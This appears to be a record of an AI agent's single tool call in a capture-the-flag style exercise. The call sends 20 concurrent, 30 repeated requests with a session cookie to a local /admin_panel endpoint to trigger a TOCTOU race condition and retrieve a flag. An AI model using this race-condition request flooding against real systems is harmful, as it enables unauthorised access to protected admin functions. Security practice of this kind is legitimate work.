# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 repeat 展开并发请求观察 TOCTOU 竞态","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":20,"fuzztag":true,"keyword":"flag","max-body-size":1024,"max-requests":30,"packet":"GET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:32881\r\nCookie: session=hiUlcCexPbhMfO9zA2UgwbFJvtSqGMtoEAkgfx10fgk\r\n\r\n{{repeat(30)}}"},"identifier":"race_admin_panel_repeat30"}
```

